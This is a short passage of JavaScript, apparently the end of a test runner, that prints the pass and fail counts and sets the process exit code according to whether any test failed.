console.log(`\n${pass} PASS / ${fail} FAIL`);
process.exit(fail ? 1 : 0);
